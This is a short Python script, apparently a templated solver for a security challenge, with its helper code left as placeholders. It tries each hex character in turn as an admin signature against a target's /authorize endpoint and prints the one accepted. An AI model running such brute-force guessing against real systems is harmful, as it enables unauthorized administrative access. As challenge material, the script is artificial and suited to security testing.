#!/usr/bin/env python3
{{artifact:transport}}

{{artifact:selection}}

import json
import os


def main():
    target_url = os.environ["TARGET_URL"]

    def accepted(candidate):
        result = fetch_json(
            target_url,
            "/authorize",
            {"user": "admin", "signature": candidate},
            timeout=3,
        )
        return result.get("authorized") is True

    signature = first_truthy("0123456789abcdef", accepted)
    print(json.dumps({"signature": signature}))


if __name__ == "__main__":
    main()
